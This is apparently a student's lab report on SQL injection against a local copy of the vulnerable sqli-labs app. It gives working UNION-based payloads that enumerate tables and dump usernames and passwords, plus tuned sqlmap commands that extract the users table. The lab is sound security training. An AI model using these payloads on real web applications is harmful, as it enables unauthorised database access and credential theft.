# SEC-335 Class Activity 9.1 - SQLi Review
---

## 📋 Table of Contents

- [Lab Goal](#-lab-goal)
- [Environment Setup](#-environment-setup)
- [Step 1 — Start and Secure MySQL](#-step-1--start-and-secure-mysql)
- [Step 2 — Clone the SQLi Lab](#-step-2--clone-the-sqli-lab)
- [Step 3 — Configure Database Credentials](#-step-3--configure-database-credentials)
- [Step 4 — Start the Web Application](#-step-4--start-the-web-application)
- [Issue Encountered — Database Error](#-issue-encountered--database-error)
- [Step 5 — Initialize Lab Database](#-step-5--initialize-lab-database)
- [Step 6 — Enable Debug Output](#-step-6--enable-debug-output)
- [Deliverable 1 — Display Login Info](#-deliverable-1--display-login-info)
- [Deliverable 2 — Column Count Error](#-deliverable-2--column-count-error)
- [Deliverable 3 — Custom UNION Injection](#-deliverable-3--custom-union-injection)
- [Deliverable 4 — MySQL User and Database](#-deliverable-4--mysql-user-and-database)
- [Deliverable 5 — Dump Table Names](#-deliverable-5--dump-table-names)
- [Deliverable 6 — Dump Usernames and Passwords](#-deliverable-6--dump-usernames-and-passwords)
- [Deliverable 7 — SQLMap Exploitation](#-deliverable-7--sqlmap-exploitation)
- [Evidence Collected](#-evidence-collected)
- [Key Takeaways](#-key-takeaways)
- [Reflection](#-reflection)

---

## 🎯 Lab Goal

This lab focused on reviewing SQL Injection by:

- Setting up a vulnerable web application (sqli-labs)
- Identifying SQL injection vulnerabilities
- Using manual SQL injection techniques (ORDER BY, UNION)
- Extracting database information
- Using sqlmap to automate exploitation and dump database contents

---

## 🧰 Environment Setup

- **OS:** Kali Linux
- **Web App:** sqli-labs-php7
- **Server:** PHP built-in server
- **Database:** MariaDB/MySQL

**Target URL:**
```
http://127.0.0.1:8090/Less-1/?id=1
```

---

## ⚙️ Step 1 — Start and Secure MySQL

### Commands used
```bash
sudo systemctl enable mysqld
sudo systemctl start mysqld
sudo mysql_secure_installation
```

### Configuration choices

- Switch to unix_socket authentication → `n`
- Change root password → `Y`
- Remove anonymous users → `y`
- Disallow root login remotely → `y`
- Remove test database → `y`
- Reload privilege tables → `y`

---

## ⚙️ Step 2 — Clone the SQLi Lab

### Commands
```bash
mkdir -p ~/sec335/week9
cd ~/sec335/week9
git clone https://github.com/skyblueee/sqli-labs-php7.git
cd sqli-labs-php7
```

---

## ⚙️ Step 3 – Configure Database Credentials

### File edited
```bash
nano sql-connections/db-creds.inc
```

### Configuration
```php
<?php
// Give your MySQL connection username and password
$dbuser = 'root';
$dbpass = 'yourpassword';
$dbname = 'security';
$host = 'localhost';
$dbname1 = 'challenges';
?>
```

---

## ⚙️ Step 4 — Start the Web Application
```bash
php -S 127.0.0.1:8090
```

---

## ❗ Issue Encountered — Database Error

### Error observed
```
Unknown database 'security'
```

### Cause

The security database had not been created yet.

---

## 🔧 Fix — Create the Database

### Commands used
```bash
mysql -u root -p
```

**Inside MySQL:**
```sql
show databases;
create database security;
show databases;
exit;
```

---

## ⚙️ Step 5 — Initialize Lab Database

Opened in browser:
```
http://127.0.0.1:8090/sql-connections/setup-db.php
```

This created:

- `users` table
- `emails` table
- `referers` table
- `uagents` table

---

## ⚙️ Step 6 — Enable Debug Output

### File edited
```bash
nano Less-1/index.php
```

### Added
```php
error_reporting(E_ALL);
ini_set('display_errors', 1);
print("raw_sql: ".$sql."");
```

---

## 🧪 Deliverable 1 — Display Login Info

### URL
```
http://127.0.0.1:8090/Less-1/?id=1
```

### Result
```
Login name: Dumb
Password: Dumb
```

---

## 🧪 Deliverable 2 — Column Count Error

### Commands tested
```
?id=1' order by 1 -- -
?id=1' order by 2 -- -
?id=1' order by 3 -- -
?id=1' order by 4 -- -
```

### Result

- `order by 3` → works
- `order by 4` → fails

### Conclusion

The query has **3 columns**

---

## 🧪 Deliverable 3 — Custom UNION Injection

### Command
```
?id=-1' union select 1,'wu','sec335' -- -
```

### Result

Displayed:
```
Login name: wu
Password: sec335
```

---

## 🧪 Deliverable 4 — MySQL User and Database

### Command
```
?id=-1' union select 1,user(),database() -- -
```

### Result

- MySQL user: `root@localhost`
- Database: `security`

---

## 🧪 Deliverable 5 — Dump Table Names

### Command
```
?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database() -- -
```

### Result

Tables discovered:

- `users`
- `emails`
- `referers`
- `uagents`

---

## 🧪 Deliverable 6 — Dump Usernames and Passwords

### Command
```
?id=-1' union select 1,2,group_concat(username,0x3a,password) from users -- -
```

### Result

Extracted:
```
Dumb:Dumb
Angelina:I-kill-you
Dummy:p@ssword
...
```

---

## 🧪 Deliverable 7 — SQLMap Exploitation

### Initial Command
```bash
sqlmap -u "http://127.0.0.1:8090/Less-1/?id=1" --level=3 --risk=2 -D security -T users --dump --batch
```

---

## ❗ Issue Encountered — SQLMap Errors

### Errors

- HTTP 500 errors
- unable to retrieve column names

---

## 🔧 Fix Attempt 1 (FAILED)
```bash
sqlmap ... --no-cast --hex
```

### Error
```
switch '--no-cast' is incompatible with '--hex'
```

---

## 🔧 Fix Attempt 2 (SUCCESS)

### Working command
```bash
sqlmap -u "http://127.0.0.1:8090/Less-1/?id=1" --level=3 --risk=2 -D security -T users --dump --batch --technique=U --hex
```

### ✅ Final Result

Successfully dumped:
```
Database: security
Table: users

id | password | username
1  | Dumb     | Dumb
2  | I-kill-you | Angelina
3  | p@ssword | Dummy
...
```

---

## 📸 Evidence Collected

Screenshots taken for:

- Basic query (`?id=1`)
- Column error (`order by 4`)
- Custom UNION injection
- MySQL user + database
- Table enumeration
- Username/password dump
- SQLMap dump of users table

---

## 🧠 Key Takeaways

- SQL injection can reveal sensitive database information
- `ORDER BY` helps determine column count
- `UNION SELECT` allows data extraction
- `information_schema` is critical for enumeration
- `sqlmap` automates exploitation but may require tuning
- Errors like HTTP 500 can require flags like:
  - `--hex`
  - `--technique=U`

---

## 💡 Reflection

This lab demonstrated both manual and automated SQL injection techniques. I learned how to identify column counts, craft UNION queries, and extract sensitive data from a database. Troubleshooting sqlmap errors was an important part of the process, especially understanding how to adjust flags when extraction fails. This lab reinforced how dangerous SQL injection vulnerabilities are and how easily an attacker can access sensitive information if proper protections are not in place.

---